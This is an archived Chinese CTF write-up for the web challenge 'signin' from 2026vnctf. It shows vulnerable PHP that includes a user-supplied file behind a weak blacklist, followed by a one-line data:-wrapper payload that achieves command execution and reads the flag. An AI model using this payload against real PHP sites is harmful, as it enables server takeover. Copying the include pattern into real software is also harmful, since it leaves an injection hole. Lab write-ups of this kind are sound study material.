---
title: 2026vnctf
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/2026vnctf
published_at: '2026-01-31'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- emo
summary: web signin 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 <?php highlight_file(__FILE__); $blacklist = ['/', 'convert',
  'base', 'text', 'plain']; $file = $_GET['f...
license: 版权归原作者所有
content_hash: sha256:e35eb71960e250117b1660b75f9e0ec9dca5f8628a2ddb0ba72551214f382241
---

> **原文标题**：2026vnctf
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/2026vnctf>
> **发布日期**：2026-01-31 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# web

## **signin**

```
<?php
highlight_file(__FILE__);

$blacklist = ['/', 'convert', 'base', 'text', 'plain'];

$file = $_GET['file'];

foreach ($blacklist as $banned) {
    if (strpos($file, $banned) !== false) {
        die("这个是不允许的哦~");
    }
}

if (isset($file) && strlen($file) <= 20){
    include $file;
};
```

**绕过技巧：** PHP 的 `data:` 协议允许省略媒体类型（默认为 `text/plain`），写法 `data:,` 不包含任何黑名单字符，且长度极短。

```
data:,<?=`$_GET[1]`;&1=cat /f*
```

![image-20260131101118234](./images/01.webp)

## **渗透测试**
